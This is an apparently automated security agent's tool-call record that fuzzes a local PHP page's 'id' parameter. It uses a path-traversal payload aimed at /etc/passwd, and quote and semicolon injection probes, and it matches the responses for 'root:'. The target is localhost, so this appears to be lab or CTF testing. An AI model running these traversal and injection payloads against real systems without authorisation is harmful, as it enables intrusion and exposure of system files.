# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"regexp-match":"(root:|attempt|not found|base64|G1x)","url":"http://127.0.0.1:32826/post.php?id={{params(p)}}","variables":{"p":["{{base64dec({{base64(../../../etc/passwd)}})}}","ScriptKiddie-v2 ","ScriptKiddie-v2'","ScriptKiddie-v2;"]}},"identifier":"param_tampering_test"}
```

